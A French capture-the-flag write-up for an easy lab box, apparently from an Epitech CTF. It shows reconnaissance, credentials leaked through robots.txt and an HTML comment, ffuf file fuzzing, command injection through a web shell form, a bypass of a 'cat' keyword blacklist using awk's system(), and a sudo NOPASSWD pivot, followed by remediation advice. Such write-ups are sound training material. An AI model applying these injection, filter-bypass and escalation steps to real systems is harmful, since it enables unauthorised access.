# H4ck3rz

- **Catégorie :** fuzzing
- **Difficulté :** easy (844 pts)
- **Cible :** `10.10.0.69` (h4xx0r_pc)
- **Objectif :** récupérer le `user.txt`
- **Flag :** `EPI{********}`

---

## Résumé de la chaîne d'exploitation

```
Scan Nmap  →  HTTP "my 42sh" + robots.txt qui fuite /1337_53CR37_l41r
  └─> code source de la home : username caché  →  d4rk_T1t0u4N
        └─> répertoire secret : mot de passe du 42sh  →  8ES7_SHeLL_Ev4H
              └─> fuzzing (ffuf) des fichiers  →  login.php (exécution de commandes)
                    └─> command injection (RCE en www-data) + filtre de mots-clés
                          └─> bypass du filtre via awk (cat bloqué)
                                └─> sudo -l : www-data → (titouan) NOPASSWD: ALL
                                      └─> sudo -u titouan awk ... user.txt  🏁
```

---

## Techniques utilisées

- Reconnaissance réseau (scan de ports/services)
- Analyse de `robots.txt` (fuite de répertoire caché)
- Revue de code source HTML (commentaires / info cachée)
- Fuzzing web de fichiers & extensions (ffuf)
- Exécution de commandes à distance (RCE via formulaire web)
- Contournement de filtre de mots-clés (keyword filter bypass) via commande alternative (`awk`)
- Énumération des privilèges sudo (`sudo -l`)
- Élévation/pivot via `sudo -u` (NOPASSWD sur un autre utilisateur)

## Outils utilisés

`nmap`, `curl`, `whatweb`, `ffuf`, `ssh`, `awk`, `sudo`, `find`, `ls`

---

## 1. Reconnaissance - scan Nmap

```bash
nmap -sC -sV -T4 10.10.0.69
```

```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 10.0p2 Debian 7+deb13u4
80/tcp open  http    Apache/2.4.68 (Debian)
|_http-title: my 42sh
| http-robots.txt: 1 disallowed entry
|_/1337_53CR37_l41r
```

**Analyse :** un service web dont le titre est *« my 42sh »* (42sh = projet shell d'Epitech → probable **shell web / exécution de commandes**). Le script `http-robots.txt` de Nmap révèle déjà un **répertoire interdit** : `/1337_53CR37_l41r`.

---

## 2. Énumération web - indices cachés

### 2.1 Username dans le code source

`Ctrl+U` sur la page d'accueil → un commentaire HTML laissé par l'admin :

```html
<!--
    STOP READING if you're not me!
    Remember username: d4rk_T1t0u4N
  -->
```

**Username obtenu :** `d4rk_T1t0u4N` (c'est un *pseudo* - le compte système réel sera `titouan`).

### 2.2 Le répertoire secret (robots.txt)

```bash
curl -s http://10.10.0.69/1337_53CR37_l41r/
```

```
Just in case I forgot, password to my super future 42sh: 8ES7_SHeLL_Ev4H
```

**Mot de passe obtenu :** `8ES7_SHeLL_Ev4H` (mot de passe du 42sh).

> Note : `robots.txt` n'est pas un mécanisme de sécurité - il **indique** aux curieux les chemins que l'admin veut cacher.

---

## 3. Fuzzing - découverte de login.php

Le SSH ne prend pas les creds trouvés → le 42sh est côté **web**, mais introuvable dans la navigation. C'est le cœur de la box : **fuzzing de fichiers**.

```bash
ffuf -u http://10.10.0.69/FUZZ \
     -w SecLists/Discovery/Web-Content/raft-medium-files.txt \
     -e .php,.html,.txt,.phtml -mc 200,301,302,403 -t 50
```

```
login.php    [Status: 200, Size: 1310, ...]
```

**Explication :** le fuzzing de **répertoires** n'avait sorti que `/assets` et `server-status`. En basculant sur une wordlist de **fichiers** avec l'option `-e` (extensions), on découvre `login.php` - la page du 42sh.

---

## 4. RCE via le 42sh + filtre de mots-clés

`login.php` propose un champ « Shell » qui **exécute les commandes sur le serveur** :

```
id  →  uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

**RCE confirmée** en tant que `www-data`. Mais un **filtre de mots-clés** bloque certaines commandes :

```
cat user.txt  →  "Command contain some forbidden keywords. Disabled to prevent dirty hackers..."
```

**Analyse :** filtre par liste noire (blacklist) - `cat` (et probablement d'autres) est interdit. Les blacklists sont **contournables** : il suffit d'une commande équivalente non listée.

---

## 5. Contournement du filtre + énumération

`awk` n'est pas filtré. Il lit des fichiers **et** peut exécuter du shell (GTFOBins) :

```bash
awk '{print}' login.php               # lecture de fichier sans "cat"
awk 'BEGIN{system("id")}'             # exécution de commande
```

Énumération de l'arborescence et des utilisateurs :

```bash
ls -la /home
```

```
drwx------ 1 titouan titouan 4096 titouan       # /home/titouan en 700 -> illisible par www-data
```

`user.txt` est dans `/home/titouan` (mode `700`) → **inaccessible à www-data** directement. Il faut passer **titouan**.

---

## 6. Élévation - sudo -u titouan (NOPASSWD)

```bash
sudo -l
```

```
User www-data may run the following commands on h4xx0r_pc:
    (titouan) NOPASSWD: ALL
```

**Analyse :** `www-data` peut exécuter **n'importe quelle commande en tant que `titouan`, sans mot de passe**. C'est le pivot direct vers le compte cible.

---

## 7. Récupération du flag

On combine `sudo -u titouan` (pour les droits) et `awk` (pour contourner le filtre `cat`) :

```bash
sudo -u titouan awk '{print}' /home/titouan/user.txt
```

```
EPI{********}
```

🏁 **Challenge validé.**

---

## Remédiations (bonnes pratiques défensives)

- **Ne jamais exécuter d'entrées utilisateur en shell** : le 42sh web est une RCE par conception. Si de l'exécution est nécessaire, utiliser une allowlist stricte de commandes et des API dédiées, jamais `system()`/`exec()` sur une chaîne libre.
- **Un filtre par blacklist est inefficace** : bloquer `cat` laisse passer `awk`, `tac`, `head`, `nl`, `xxd`, l'obfuscation (`c""at`)… Préférer une **whitelist** (ou ne rien exécuter du tout).
- **Ne pas exposer de secrets dans `robots.txt` / le code source / des fichiers web** : le username et le mot de passe étaient triviaux à trouver (commentaire HTML, répertoire « caché »). La sécurité par l'obscurité ne protège rien.
- **Principe du moindre privilège sur sudo** : `www-data (titouan) NOPASSWD: ALL` transforme une RCE web en accès complet au compte titouan. Le compte de service web ne devrait avoir **aucun** droit sudo.
- **Désactiver le listing / durcir Apache** et retirer les répertoires de dev (`/1337_53CR37_l41r`, pages non liées) avant mise en production.
